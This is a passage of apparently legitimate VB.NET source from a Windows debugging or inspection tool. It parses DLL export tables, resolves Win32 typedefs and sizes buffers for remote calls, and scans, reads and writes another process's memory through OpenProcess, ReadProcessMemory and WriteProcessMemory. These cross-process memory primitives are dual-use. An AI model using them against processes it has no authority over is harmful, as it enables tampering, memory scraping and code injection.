        AppUtils.DebugLog("ParseExports", $"Export directory: Functions={numberOfFunctions} Names={numberOfNames} OrdinalBase={ordinalBase}", debugAction)

        If numberOfFunctions = 0 OrElse numberOfFunctions > 65535 Then
            AppUtils.DebugLog("ParseExports", $"Invalid NumberOfFunctions: {numberOfFunctions}", debugAction)
            Return Array.Empty(Of String)()
        End If

        Dim funcTableOffset = pe.RvaToOffset(addressOfFunctions)
        Dim nameTableOffset = If(numberOfNames > 0, pe.RvaToOffset(addressOfNames), -1)
        Dim ordTableOffset = If(numberOfNames > 0, pe.RvaToOffset(addressOfNameOrdinals), -1)

        If funcTableOffset < 0 Then
            AppUtils.DebugLog("ParseExports", $"Function table RVA could not be mapped: 0x{addressOfFunctions:X}", debugAction)
            Return Array.Empty(Of String)()
        End If

        AppUtils.DebugLog("ParseExports", $"Function table @ 0x{funcTableOffset:X}  Name table @ 0x{nameTableOffset:X}  Ordinal table @ 0x{ordTableOffset:X}", debugAction)

        ' ── Build name→ordinalIndex lookup from the named export tables ──────────
        ' ordinalSlot = nameOrdinalTable[i] — this is the 0-based index into
        ' AddressOfFunctions, not the exported ordinal number.
        Dim nameByOrdinalSlot As New Dictionary(Of UShort, String)()

        If numberOfNames > 0 AndAlso nameTableOffset >= 0 AndAlso ordTableOffset >= 0 Then
            For i As Integer = 0 To CInt(Math.Min(numberOfNames, 65535UI)) - 1
                Try
                    Dim nameRvaPos = nameTableOffset + i * 4
                    If nameRvaPos + 4 > data.Length Then Exit For
                    Dim nameRVA As UInteger = BitConverter.ToUInt32(data, nameRvaPos)
                    Dim nameOffset = pe.RvaToOffset(nameRVA)
                    If nameOffset < 0 OrElse nameOffset >= data.Length Then Continue For

                    Dim nameEnd = nameOffset
                    While nameEnd < data.Length AndAlso data(nameEnd) <> 0 AndAlso nameEnd - nameOffset < 512
                        nameEnd += 1
                    End While
                    Dim funcName As String = System.Text.Encoding.ASCII.GetString(data, nameOffset, nameEnd - nameOffset)
                    If funcName.Length = 0 Then Continue For

                    Dim ordPos = ordTableOffset + i * 2
                    If ordPos + 2 > data.Length Then Continue For
                    Dim ordSlot As UShort = BitConverter.ToUInt16(data, ordPos)
                    nameByOrdinalSlot(ordSlot) = funcName
                Catch
                    Continue For
                End Try
            Next
        End If

        ' ── Walk every slot in AddressOfFunctions ─────────────────────────────
        ' Named exports:        slot has a matching name in nameByOrdinalSlot
        ' Ordinal-only exports: slot has an RVA but no name entry
        ' Forwarded exports:    RVA falls within the export directory VA range
        Dim exportedFunctions As New List(Of String)
        Dim forwardedCount As Integer = 0
        Dim ordinalOnlyCount As Integer = 0

        For slot As Integer = 0 To CInt(numberOfFunctions) - 1
            Try
                Dim funcRvaPos = funcTableOffset + slot * 4
                If funcRvaPos + 4 > data.Length Then Continue For
                Dim functionRVA As UInteger = BitConverter.ToUInt32(data, funcRvaPos)
                If functionRVA = 0 Then Continue For  ' gap / unimplemented ordinal

                ' ── Forwarded export detection ───────────────────────────────
                If functionRVA >= exportDirVA AndAlso functionRVA < exportDirEnd Then
                    ' The RVA points into the export directory itself — it's a
                    ' forward string, not executable code.  Log it and skip.
                    Dim fwdOff = pe.RvaToOffset(functionRVA)
                    Dim fwdName As String = "(unknown)"
                    If fwdOff >= 0 AndAlso fwdOff < data.Length Then
                        Dim fwdEnd = fwdOff
                        While fwdEnd < data.Length AndAlso data(fwdEnd) <> 0 AndAlso fwdEnd - fwdOff < 256
                            fwdEnd += 1
                        End While
                        fwdName = System.Text.Encoding.ASCII.GetString(data, fwdOff, fwdEnd - fwdOff)
                    End If
                    Dim dispName As String = If(nameByOrdinalSlot.ContainsKey(CUShort(slot)),
                                               nameByOrdinalSlot(CUShort(slot)),
                                               $"#{ordinalBase + CUInt(slot)}")
                    forwardedCount += 1
                    Continue For
                End If

                ' ── Named or ordinal-only export ─────────────────────────────
                Dim exportName As String
                If nameByOrdinalSlot.ContainsKey(CUShort(slot)) Then
                    exportName = nameByOrdinalSlot(CUShort(slot))
                Else
                    ' Ordinal-only — emit as "#<ordinal>" so callers can find it
                    exportName = $"#{ordinalBase + CUInt(slot)}"
                    ordinalOnlyCount += 1
                End If

                exportedFunctions.Add($"{exportName}:0x{functionRVA:X8}")
            Catch
                Continue For
            End Try
        Next

        AppUtils.DebugLog("ParseExports", $"Parsed {exportedFunctions.Count} callable exports " &
                          $"({ordinalOnlyCount} ordinal-only, {forwardedCount} forwarded/skipped)", debugAction)
        Return exportedFunctions.OrderBy(Function(f) f.Substring(0, f.IndexOf(":"c)),
                                 StringComparer.Ordinal).ToArray()
    End Function

    ' Public entry point: validation happens inside ParsePe; the sort is
    ' built into GetDllExportedFunctions. This wrapper adds a friendly name
    ' plus exception-to-empty conversion for callers that don't want to
    ' handle parse failures.
    Public Function GetDllExportedFunctionsFormatted(dllPath As String, Optional debugAction As Action(Of String) = Nothing) As String()
        Try
            AppUtils.DebugLog("ParseExports", $"Starting export parsing for DLL: {dllPath}", debugAction)
            Return GetDllExportedFunctions(dllPath, debugAction)
        Catch ex As Exception
            AppUtils.DebugLog("ParseExports", $"Error: {ex.GetType.Name} - {ex.Message}", debugAction)
            Return Array.Empty(Of String)()
        End Try
    End Function

    Public Function GetReadableMemoryRegions(procId As Integer,
                                             Optional debugAction As Action(Of String) = Nothing,
                                             Optional maxBytesPerRegion As Integer = 4096,
                                             Optional progressAction As Action(Of Integer, Integer) = Nothing) As List(Of MemoryRegionResult)

        Dim results As New List(Of MemoryRegionResult)()

        Dim handle = OpenProcess(PROCESS_VM_READ Or PROCESS_QUERY_INFORMATION, False, CUInt(procId))
        If handle = IntPtr.Zero Then
            AppUtils.DebugLog("MemScan", $"OpenProcess failed (err={Marshal.GetLastWin32Error()})", debugAction)
            Return results
        End If

        Try
            Dim addr As Long = 0
            Dim mbi As MEMORY_BASIC_INFORMATION
            Dim mbiSize As Integer = Marshal.SizeOf(mbi)

            ' Pre-allocate a reusable read buffer — avoids per-region heap allocation.
            ' The buffer is trimmed to actual bytes read before storing.
            Dim readBuf(maxBytesPerRegion - 1) As Byte

            Do While addr >= 0 ' addr goes negative on x64 when it wraps past 0x7FFFFFFFFFFFFFFF

                Dim queryResult = Vqe(handle, New IntPtr(addr), mbi, mbiSize)
                If queryResult = 0 Then
                    AppUtils.DebugLog("MemScan", "VirtualQueryEx failed or reached end of address space", debugAction)
                    Exit Do
                End If

                ' RegionSize is an IntPtr; on x64 it can exceed Int32.MaxValue.
                ' Clamp to maxBytesPerRegion for the read; keep the true size for display.
                Dim regionSizeFull As Long = mbi.RegionSize.ToInt64()

                ' Advance past this region regardless of whether we read it
                Dim nextAddr As Long = CLng(mbi.BaseAddress.ToInt64()) + regionSizeFull
                If nextAddr <= addr Then Exit Do  ' overflow guard

                ' Only read committed, readable, non-guard memory
                If mbi.State = MEM_COMMIT AndAlso IsReadableProtection(mbi.Protect) Then

                    Dim readSize As Integer = CInt(Math.Min(regionSizeFull, maxBytesPerRegion))

                    If readSize > 0 Then
                        Dim bytesRead As Integer = 0

                        If Rpm(handle, mbi.BaseAddress, readBuf, readSize, bytesRead) AndAlso bytesRead > 0 Then
                            ' Copy only the bytes that were actually read — no double allocation
                            Dim actual(bytesRead - 1) As Byte
                            Buffer.BlockCopy(readBuf, 0, actual, 0, bytesRead)

                            results.Add(New MemoryRegionResult With {
                                .Region = mbi,
                                .Data = actual
                            })

                            progressAction?.Invoke(results.Count, -1)
                        End If
                    End If
                End If

                addr = nextAddr
            Loop

            AppUtils.DebugLog("MemScan", $"Finished reading memory regions. Total readable regions: {results.Count}", debugAction)
        Catch ex As Exception
            AppUtils.DebugLog("MemScan", $"Error while reading memory regions: {ex.GetType.Name} - {ex.Message}", debugAction)
        Finally
            CloseHandle(handle)
        End Try

        Return results
    End Function

    Public Function DecodeProtection(protect As UInteger) As String
        Dim parts As New List(Of String)

        If (protect And &H1UI) <> 0 Then parts.Add("NOACCESS")
        If (protect And &H2UI) <> 0 Then parts.Add("READONLY")
        If (protect And &H4UI) <> 0 Then parts.Add("READWRITE")
        If (protect And &H8UI) <> 0 Then parts.Add("WRITECOPY")

        If (protect And &H10UI) <> 0 Then parts.Add("EXECUTE")
        If (protect And &H20UI) <> 0 Then parts.Add("EXECUTE_READ")
        If (protect And &H40UI) <> 0 Then parts.Add("EXECUTE_READWRITE")
        If (protect And &H80UI) <> 0 Then parts.Add("EXECUTE_WRITECOPY")

        If (protect And &H100UI) <> 0 Then parts.Add("GUARD")
        If (protect And &H200UI) <> 0 Then parts.Add("NOCACHE")
        If (protect And &H400UI) <> 0 Then parts.Add("WRITECOMBINE")

        If parts.Count = 0 Then
            Return "UNKNOWN (0x" & protect.ToString("X") & ")"
        End If

        Return String.Join(" | ", parts)
    End Function

    Private Function IsReadableProtection(protect As UInteger) As Boolean
        ' Exclude PAGE_GUARD — reading a guard page triggers STATUS_GUARD_PAGE_VIOLATION
        If (protect And PAGE_GUARD) <> 0 Then Return False
        Return (protect And &H2UI) <> 0 OrElse       ' READONLY
               (protect And &H4UI) <> 0 OrElse       ' READWRITE
               (protect And &H8UI) <> 0 OrElse       ' WRITECOPY
               (protect And &H20UI) <> 0 OrElse      ' EXECUTE_READ
               (protect And &H40UI) <> 0 OrElse      ' EXECUTE_READWRITE
               (protect And &H80UI) <> 0             ' EXECUTE_WRITECOPY
    End Function

    ' Decodes the Type field of MEMORY_BASIC_INFORMATION to a short label.
    Public Function DecodeMemType(memType As UInteger) As String
        Select Case memType
            Case MEM_IMAGE : Return "IMG"
            Case MEM_MAPPED : Return "MAP"
            Case MEM_PRIVATE : Return "PRV"
            Case Else : Return $"0x{memType:X}"
        End Select
    End Function

    ' =========================================================================
    ' Type-tree model
    ' =========================================================================
    ' Mirrors the recursive shape DbgHelp gives us for any type (SymTag)
    ' instead of flattening it to a display string the way
    ' SymbolResolver.ResolveTypeName does. Built by SymbolResolver.
    ' ResolveTypeTree / TryResolveTypeTreeByName and consumed by
    ' SnippetTemplateBuilder.vb for idiom matching and member-name hints in
    ' auto-generated snippets.

    Public Enum NativeNodeKind
        BaseScalar
        Pointer
        Struct
        Array
        Enum_
        FunctionPointer
        Unknown
    End Enum

    Public Class NativeTypeNode
        Public Property Kind As NativeNodeKind = NativeNodeKind.Unknown
        Public Property TypeName As String = "?"
        Public Property Size As Integer = 0
        Public Property HasBitfields As Boolean = False
        Public Property IsUnion As Boolean = False
        Public Property Pointee As NativeTypeNode = Nothing      ' set when Kind = Pointer or Array
        Public Property ArrayLength As Integer = 0               ' set when Kind = Array
        Public Property Members As List(Of NativeTypeMember) = Nothing  ' set when Kind = Struct
    End Class

    Public Class NativeTypeMember
        Public Property Name As String
        Public Property Offset As Integer
        Public Property Type As NativeTypeNode
    End Class

    ' Returns True when a Win32 type name represents a pointer (P* / LP* prefix or *-suffix).
    ' Correctly excludes Windows enum typedefs that share the P-prefix naming convention,
    ' and function-pointer typedefs which are callable addresses, not data pointers.
    Public Function IsPointerKind(typeName As String) As Boolean
        Dim t As String = typeName.ToUpperInvariant().Trim()

        ' SC_HANDLE / SC_LOCK don't follow the H* or P* convention but are pointer-width.
        If t = "SC_HANDLE" OrElse t = "SC_LOCK" Then Return True

        ' Function-pointer typedefs — these are callable addresses (FARPROC-equivalent),
        ' never pointers to an output data buffer.  They should not get an out-buf row.
        ' GetNativeFieldLayout returns ptrSize/function* for these, which is correct for
        ' the call ABI, but they must be excluded from the IsPointerKind → needsOutBuf path.
        If t.EndsWith("_CALLBACK") OrElse t.EndsWith("_ROUTINE") OrElse
           t.EndsWith("_PROC") OrElse t.EndsWith("_FUNCTION") OrElse
           t = "FARPROC" OrElse t = "PROC" OrElse t = "NEARPROC" Then Return False

        ' Enum / integer types that look like pointers due to their naming but are NOT.
        ' EndsWith("_CLASS") covers *INFOCLASS and *_INFORMATION_CLASS enums.
        ' EndsWith("_TYPE") is intentionally NOT used as a blanket exclusion because
        ' POBJECT_TYPE, PFILE_TYPE, etc. are genuine pointer types — only the non-prefixed
        ' form (e.g. "OBJECT_TYPE", "PIPE_TYPE") is an enum; the P* form is a pointer.
        If t.EndsWith("CLASS") OrElse t.EndsWith("INFOCLASS") OrElse t.EndsWith("_CLASS") Then Return False

        ' Explicit non-pointer enum types that would otherwise pass the P* heuristic.
        If t = "PROCESSDPIAWARE" OrElse t = "PRIORITY_CLASS" OrElse
           t = "OBJECT_INFORMATION_CLASS" OrElse t = "FILE_INFORMATION_CLASS" OrElse
           t = "FS_INFORMATION_CLASS" OrElse t = "KEY_INFORMATION_CLASS" OrElse
           t = "KEY_VALUE_INFORMATION_CLASS" OrElse t = "MEMORY_INFORMATION_CLASS" OrElse
           t = "SECTION_INFORMATION_CLASS" OrElse t = "TOKEN_INFORMATION_CLASS" OrElse
           t = "PIPE_TYPE" OrElse t = "PIPE_ACCESS" OrElse
           t = "PAGE_TYPE" OrElse t = "MEM_TYPE" Then Return False

        Return t.EndsWith("*") OrElse t.StartsWith("LP") OrElse
               (t.StartsWith("P") AndAlso t.Length > 1 AndAlso Char.IsUpper(t(1))) OrElse
               t = "PVOID" OrElse t = "LPVOID"
    End Function

    ' CRT errno name lookup — covers POSIX errno values used by msvcrt/ucrtbase.
    ' Called after remote CRT calls to decode the errno integer into a symbol name.
    ' Static lookup table — O(1) vs the O(n)/binary-search Select Case it replaces,
    ' and a single line per code to add/edit rather than a four-line Case block.
    Private ReadOnly CrtErrnoNames As New Dictionary(Of Integer, String) From {
        {0, "OK"}, {1, "EPERM"}, {2, "ENOENT"}, {3, "ESRCH"}, {4, "EINTR"},
        {5, "EIO"}, {6, "ENXIO"}, {7, "E2BIG"}, {8, "ENOEXEC"}, {9, "EBADF"},
        {10, "ECHILD"}, {11, "EAGAIN"}, {12, "ENOMEM"}, {13, "EACCES"}, {14, "EFAULT"},
        {16, "EBUSY"}, {17, "EEXIST"}, {18, "EXDEV"}, {19, "ENODEV"}, {20, "ENOTDIR"},
        {21, "EISDIR"}, {22, "EINVAL"}, {23, "ENFILE"}, {24, "EMFILE"}, {25, "ENOTTY"},
        {27, "EFBIG"}, {28, "ENOSPC"}, {29, "ESPIPE"}, {30, "EROFS"}, {31, "EMLINK"},
        {32, "EPIPE"}, {33, "EDOM"}, {34, "ERANGE"}, {36, "EDEADLK"}, {38, "ENAMETOOLONG"},
        {39, "ENOLCK"}, {40, "ENOSYS"}, {41, "ENOTEMPTY"}, {42, "EILSEQ"}, {80, "STRUNCATE"}
    }

    Public Function CrtErrnoName(errno As Integer) As String
        Dim name As String = Nothing
        If CrtErrnoNames.TryGetValue(errno, name) Then Return name
        Return $"errno={errno}"
    End Function

    Public Structure NativeFieldLayout
        Public Size As Integer
        Public Alignment As Integer
        Public DisplayType As String
    End Structure

    ' Well-known Win32 typedef chains used by GetNativeFieldLayout / ResolveTypedefFull.
    ' Grouped loosely: scalars, handles (kernel/GDI/shell/crypto/controls/DDE/ETW),
    ' service handles, pointers, string aliases.
    Public ReadOnly _typedefs As New Dictionary(Of String, String)(StringComparer.OrdinalIgnoreCase) From
    {
        {"DWORD", "ULONG"},
        {"DWORD32", "ULONG"},
        {"ULONG32", "ULONG"},
        {"LONG32", "LONG"},
        {"ACCESS_MASK", "DWORD"},
        {"REGSAM", "ACCESS_MASK"},
        {"SECURITY_INFORMATION", "DWORD"},
        {"SECURITY_DESCRIPTOR_CONTROL", "WORD"},
        {"HANDLE", "PVOID"},
        {"HWND", "HANDLE"},
        {"HINSTANCE", "HANDLE"},
        {"HMODULE", "HANDLE"},
        {"HDC", "HANDLE"},
        {"HKEY", "HANDLE"},
        {"HFILE", "HANDLE"},
        {"HGLOBAL", "HANDLE"},
        {"HLOCAL", "HANDLE"},
        {"HMENU", "HANDLE"},
        {"HICON", "HANDLE"},
        {"HCURSOR", "HANDLE"},
        {"HBRUSH", "HANDLE"},
        {"HFONT", "HANDLE"},
        {"HBITMAP", "HANDLE"},
        {"HPEN", "HANDLE"},
        {"HRGN", "HANDLE"},
        {"HRSRC", "HANDLE"},
        {"HWINSTA", "HANDLE"},
        {"HDESK", "HANDLE"},
        {"HTOKEN", "HANDLE"},
        {"HACCEL", "HANDLE"},
        {"HPALETTE", "HANDLE"},
        {"HENHMETAFILE", "HANDLE"},
        {"HMETAFILE", "HANDLE"},
        {"HMONITOR", "HANDLE"},
        {"HRAWINPUT", "HANDLE"},
        {"HDEVNOTIFY", "HANDLE"},
        {"HPOWERNOTIFY", "HANDLE"},
        {"HWINEVENTHOOK", "HANDLE"},
        {"HHOOK", "HANDLE"},
        {"HTHEME", "HANDLE"},
        {"HPSS", "HANDLE"},
        {"HSTRING", "HANDLE"},
        {"HSECTION", "HANDLE"},
        {"SC_HANDLE", "HANDLE"},
        {"SC_LOCK", "HANDLE"},
        {"HINTERNET", "HANDLE"},
        {"HCERTSTORE", "HANDLE"},
        {"HCERTCHAINENGINE", "HANDLE"},
        {"HCRYPTPROV", "HANDLE"},
        {"HCRYPTKEY", "HANDLE"},
        {"HCRYPTHASH", "HANDLE"},
        {"HCRYPTMSG", "HANDLE"},
        {"BCRYPT_ALG_HANDLE", "HANDLE"},
        {"BCRYPT_KEY_HANDLE", "HANDLE"},
        {"BCRYPT_HASH_HANDLE", "HANDLE"},
        {"BCRYPT_SECRET_HANDLE", "HANDLE"},
        {"NCRYPT_PROV_HANDLE", "HANDLE"},
        {"NCRYPT_KEY_HANDLE", "HANDLE"},
        {"NCRYPT_SECRET_HANDLE", "HANDLE"},
        {"HTREEITEM", "HANDLE"},
        {"HIMAGELIST", "HANDLE"},
        {"HDPA", "HANDLE"},
        {"HDSA", "HANDLE"},
        {"HCONV", "HANDLE"},
        {"HCONVLIST", "HANDLE"},
        {"HDDEDATA", "HANDLE"},
        {"HSZ", "HANDLE"},
        {"TRACEHANDLE", "ULONGLONG"},
        {"REGHANDLE", "ULONGLONG"},
        {"PVOID", "VOID*"},
        {"LPVOID", "VOID*"},
        {"LPCVOID", "VOID*"},
        {"SIZE_T", "ULONG_PTR"},
        {"SSIZE_T", "LONG_PTR"},
        {"KAFFINITY", "ULONG_PTR"},
        {"SOCKET", "UINT_PTR"},
        {"BOOL", "INT"},
        {"WINBOOL", "INT"},
        {"TCHAR", "WCHAR"},
        {"TBYTE", "WCHAR"},
        {"LPCWCH", "WCHAR*"},
        {"LPCCH", "CHAR*"},
        {"PCWSTR", "WCHAR*"},
        {"LPCWSTR", "WCHAR*"},
        {"PCSTR", "CHAR*"},
        {"LPCSTR", "CHAR*"},
        {"PCSZ", "CHAR*"},
        {"PCZZWSTR", "WCHAR*"},
        {"PZZWSTR", "WCHAR*"},
        {"PCWCH", "WCHAR*"},
        {"PCH", "CHAR*"},
        {"PCCH", "CHAR*"},
        {"PCANSI_STRING", "VOID*"},
        {"PCOEM_STRING", "VOID*"},
        {"PCUNICODE_STRING", "VOID*"}
    }

    Public Function ResolveTypedefFull(typeName As String) As String
        Dim t As String = typeName.Trim().ToUpperInvariant()
        t = t.Replace(" *", "*").Replace("* ", "*")

        If t.EndsWith("*") Then
            Dim baseType = t.Substring(0, t.Length - 1).Trim()
            Return ResolveTypedefFull(baseType) & "*"
        End If

        ' Only expand LP/P prefix when the remainder starts with an uppercase
        ' letter or digit (i.e. looks like a type name token, not a keyword).
        ' This prevents PASCAL → ASCAL*, PROC → ROC*, PROTECTED → ROTECTED*, etc.
        If t.StartsWith("LP") AndAlso t.Length > 2 Then
            Dim rest = t.Substring(2)
            If rest.Length > 0 AndAlso (Char.IsUpper(rest(0)) OrElse Char.IsDigit(rest(0))) Then
                Return ResolveTypedefFull(rest) & "*"
            End If
        End If

        If t.StartsWith("P") AndAlso t.Length > 1 Then
            Dim rest = t.Substring(1)
            ' Only expand if: remainder starts with uppercase and is not a single
            ' letter (avoids "PC" → "C*" etc.) and is not a known non-pointer word.
            Dim knownNonPointer As String() = {"ASCAL", "ROC", "RIVATE", "UBLIC",
                                               "ROTECTED", "ARAMETER", "ROPERTY",
                                               "ROPID", "TRSIZE", "ROCESS"}
            If rest.Length > 1 AndAlso Char.IsUpper(rest(0)) AndAlso
               Not knownNonPointer.Any(Function(w) rest.Equals(w, StringComparison.OrdinalIgnoreCase)) Then
                ' Additional guard: check the result makes sense by seeing if the
                ' remainder resolves to something known, to avoid cascading bad expansions.
                Dim candidate = ResolveTypedefFull(rest)
                ' If the resolved form contains "UNKNOWN" it was a dead-end; don't expand.
                If Not candidate.ToUpperInvariant().StartsWith("UNKNOWN") Then
                    Return candidate & "*"
                End If
            End If
        End If

        Dim current = t
        Dim visited As New HashSet(Of String)(StringComparer.OrdinalIgnoreCase)
        While _typedefs.ContainsKey(current)
            If visited.Contains(current) Then Exit While
            visited.Add(current)
            current = _typedefs(current).Trim().ToUpperInvariant()
        End While
        Return current
    End Function

    Public Function GetNativeFieldLayout(typeName As String, ptrSize As Integer) As NativeFieldLayout
        Dim original As String = typeName
        Dim resolved As String = ResolveTypedefFull(original)
        Dim t As String = resolved.Trim().ToUpperInvariant()
        t = t.Replace("CONST ", "").Replace("STRUCT ", "").Replace("ENUM ", "") _
             .Replace("UNION ", "").Replace("VOLATILE ", "").Replace("SIGNED ", "") _
             .Replace("UNSIGNED ", "").Trim()
        t = t.Replace(" *", "*").Replace("* ", "*")

        If t.Contains("(*)") OrElse (t.Contains("(") AndAlso t.Contains(")") AndAlso t.Contains("*")) Then
            Return New NativeFieldLayout With {.Size = ptrSize, .Alignment = ptrSize, .DisplayType = "function*"}
        End If

        If t.EndsWith("*") Then
            Return New NativeFieldLayout With {.Size = ptrSize, .Alignment = ptrSize, .DisplayType = t}
        End If

        If t = "VOID" Then
            Return New NativeFieldLayout With {.Size = 0, .Alignment = 1, .DisplayType = "void"}
        End If

        If t = "BOOLEAN" OrElse t = "BYTE" OrElse t = "CHAR" OrElse
           t = "UCHAR" OrElse t = "INT8" OrElse t = "UINT8" OrElse t = "CCHAR" Then
            Return New NativeFieldLayout With {.Size = 1, .Alignment = 1, .DisplayType = t}
        End If

        If t = "WORD" OrElse t = "USHORT" OrElse t = "SHORT" OrElse
           t = "INT16" OrElse t = "UINT16" OrElse t = "WCHAR" Then
            Return New NativeFieldLayout With {.Size = 2, .Alignment = 2, .DisplayType = t}
        End If

        If t = "BOOL" OrElse t = "INT" OrElse t = "UINT" OrElse
           t = "LONG" OrElse t = "ULONG" OrElse
           t = "DWORD" OrElse t = "INT32" OrElse t = "UINT32" OrElse
           t = "FLOAT" OrElse t = "HRESULT" OrElse t = "NTSTATUS" OrElse
           t = "LCID" OrElse t = "ATOM" OrElse t = "COLORREF" OrElse
           t = "LCTYPE" OrElse t = "CALID" OrElse t = "PROPID" OrElse
           t = "SCODE" OrElse t = "__INT32" Then
            Return New NativeFieldLayout With {.Size = 4, .Alignment = 4, .DisplayType = t}
        End If

        If t = "LONGLONG" OrElse t = "ULONGLONG" OrElse
           t = "LONG64" OrElse t = "ULONG64" OrElse
           t = "INT64" OrElse t = "UINT64" OrElse
           t = "DWORDLONG" OrElse t = "DOUBLE" OrElse
           t = "__INT64" OrElse t = "USN" Then
            Return New NativeFieldLayout With {.Size = 8, .Alignment = Math.Min(ptrSize, 8), .DisplayType = t}
        End If

        If t = "ULONG_PTR" OrElse t = "LONG_PTR" OrElse
           t = "DWORD_PTR" OrElse t = "INT_PTR" OrElse
           t = "UINT_PTR" OrElse t = "WPARAM" OrElse
           t = "LPARAM" OrElse t = "LRESULT" OrElse
           t = "SIZE_T" OrElse t = "SSIZE_T" OrElse
           t = "HALF_PTR" OrElse t = "SOCKET" OrElse
           t = "KAFFINITY" Then
            Return New NativeFieldLayout With {.Size = ptrSize, .Alignment = ptrSize, .DisplayType = t}
        End If

        If t = "GUID" OrElse t = "UUID" Then
            Return New NativeFieldLayout With {.Size = 16, .Alignment = 4, .DisplayType = "GUID"}
        End If

        If t = "DECIMAL" Then
            Return New NativeFieldLayout With {.Size = 16, .Alignment = 4, .DisplayType = "DECIMAL"}
        End If

        ' Windows enums are always 32-bit integers (underlying int / DWORD).
        ' *INFOCLASS, *CLASS, and other well-known enum typedefs all have size 4.
        ' Recognising them here prevents the ptrSize fallback from returning 8 on
        ' x64 and showing a misleading "hex (8 bytes)" badge in the resolved-params UI.
        If t.EndsWith("INFOCLASS") OrElse t.EndsWith("_CLASS") OrElse
           t = "PROCESSINFOCLASS" OrElse t = "THREADINFOCLASS" OrElse
           t = "OBJECT_INFORMATION_CLASS" OrElse t = "FILE_INFORMATION_CLASS" OrElse
           t = "FS_INFORMATION_CLASS" OrElse t = "KEY_INFORMATION_CLASS" OrElse
           t = "KEY_VALUE_INFORMATION_CLASS" OrElse t = "MEMORY_INFORMATION_CLASS" OrElse
           t = "SECTION_INFORMATION_CLASS" OrElse t = "TOKEN_INFORMATION_CLASS" OrElse
           t = "SYSTEM_INFORMATION_CLASS" OrElse t = "SYSDBG_COMMAND" OrElse
           t = "PROCESSDPIAWARE" OrElse t = "PRIORITY_CLASS" Then
            Return New NativeFieldLayout With {.Size = 4, .Alignment = 4, .DisplayType = t}
        End If

        Return New NativeFieldLayout With {
            .Size = ptrSize,
            .Alignment = ptrSize,
            .DisplayType = "unknown/fallback: " & t
        }
    End Function

    ' =========================================================================
    ' Output buffer sizing
    ' =========================================================================

    ' Returns the number of bytes that must be allocated in the remote process
    ' to serve as an output buffer for a parameter of the given type.
    '
    ' For pointer-to-struct types the size is obtained from DbgHelp via
    ' SymbolResolver.GetStructSize, which queries the PDB and caches the result.
    ' For plain pointer-to-scalar types (PULONG, PHANDLE, …) the pointee scalar
    ' size is derived from GetNativeFieldLayout without a PDB round-trip.
    '
    ' The optional ByRef resolved parameter is set to True when a genuine size was
    ' determined (from GetNativeFieldLayout or DbgHelp), and False when the return
    ' value is just ptrSize used as a safe-minimum sentinel.  Callers that need to
    ' distinguish "DbgHelp said 8 bytes" from "I have no idea, here is ptrSize"
    ' must check this flag before storing the result.
    Public Function GetOutputBufferSize(typeName As String, ptrSize As Integer,
                                        Optional ByRef resolved As Boolean = False) As Integer
        resolved = False
        Dim t = typeName.Trim().ToUpperInvariant()

        ' Strip one pointer level to get the inner type name.
        ' The explicit "*" suffix is checked FIRST and unconditionally: it is an
        ' unambiguous C-style pointer marker, whereas the P/LP Hungarian-notation
        ' prefix is only a *naming convention* on the base type. Checking the
        ' prefix first is wrong whenever the underlying struct name itself starts
        ' with 'P' and is written with a "*" suffix (e.g. "PROCESS_BASIC_INFORMATION*",
        ' "PEB*", "PORT_MESSAGE*") — stripping a leading 'P' character there mangles
        ' the type name (e.g. "ROCESS_BASIC_INFORMATION*", with the "*" still attached),
        ' which GetNativeFieldLayout then resolves via its EndsWith("*") fallback to
        ' just ptrSize and marks as "resolved". The result was a silently undersized
        ' remote output buffer for any such struct, instead of the real DbgHelp size.
        Dim inner As String = t
        If inner.EndsWith("*") Then
            inner = inner.Substring(0, inner.Length - 1).Trim()
        ElseIf inner.StartsWith("LP") AndAlso inner.Length > 2 Then
            inner = inner.Substring(2)
        ElseIf inner.StartsWith("P") AndAlso inner.Length > 1 Then
            inner = inner.Substring(1)
        End If

        ' If the inner type is a known scalar, return its size directly —
        ' no PDB lookup needed for PULONG → ULONG (4), PHANDLE → VOID* (ptrSize), etc.
        Dim innerLayout = GetNativeFieldLayout(inner, ptrSize)
        If Not innerLayout.DisplayType.StartsWith("unknown/fallback:", StringComparison.OrdinalIgnoreCase) Then
            resolved = True
            If innerLayout.Size > 0 Then Return innerLayout.Size
            Return ptrSize
        End If

        ' Inner type is a struct unknown to GetNativeFieldLayout — ask DbgHelp.
        ' GetStructSize is cached per session so repeated calls for the same type
        ' (e.g. IO_STATUS_BLOCK appearing in many Nt* signatures) are free.
        Dim dbgSz = SymbolResolver.GetStructSize(inner)
        If dbgSz > 0 Then
            resolved = True
            Return dbgSz
        End If

        ' DbgHelp unavailable or struct not in PDB — return ptrSize as a safe minimum.
        ' resolved stays False so callers know this is a sentinel, not a real measurement.
        Return ptrSize
    End Function

    ' =========================================================================
    ' Hex dump of remote memory
    ' =========================================================================

    ' Opens the target process for VM_READ, reads <paramref name="count"/> bytes
    ' from <paramref name="addr"/>, and closes the handle.
    ' Returns Nothing on any failure (access denied, process gone, partial read, etc.).
    Public Function ReadProcessBytes(processId As Integer,
                                     addr As IntPtr,
                                     count As Integer) As Byte()
        If count <= 0 Then Return Nothing

        Dim hProc As IntPtr = OpenProcess(
            PROCESS_VM_READ Or PROCESS_QUERY_INFORMATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return Nothing

        Try
            Dim buf(count - 1) As Byte
            Dim bytesRead As Integer = 0
            If Rpm(hProc, addr, buf, count, bytesRead) AndAlso bytesRead > 0 Then
                ' Trim to actual bytes read in case the region shrank mid-read.
                If bytesRead < count Then
                    Dim trimmed(bytesRead - 1) As Byte
                    Buffer.BlockCopy(buf, 0, trimmed, 0, bytesRead)
                    Return trimmed
                End If
                Return buf
            End If
            Return Nothing
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    ' Opens the target process for VM_WRITE + VM_OPERATION, writes <paramref name="data"/>
    ' to <paramref name="addr"/>, and closes the handle.
    ' Returns False on any failure (access denied, process gone, partial write, etc.).
    Public Function WriteProcessBytes(processId As Integer,
                                      addr As IntPtr,
                                      data() As Byte) As Boolean
        If data Is Nothing OrElse data.Length = 0 Then Return False

        Dim hProc As IntPtr = OpenProcess(
            PROCESS_VM_WRITE Or PROCESS_VM_OPERATION, False, CUInt(processId))
        If hProc = IntPtr.Zero Then Return False

        Try
            Dim written As UInteger = 0
            Return WriteProcessMemory(hProc, addr, data, CUInt(data.Length), written) AndAlso
                   written = CUInt(data.Length)
        Finally
            CloseHandle(hProc)
        End Try
    End Function

    ' =========================================================================
    ' Thread register capture (x64 only; Wow64 fallback for 32-bit targets)
    ' =========================================================================
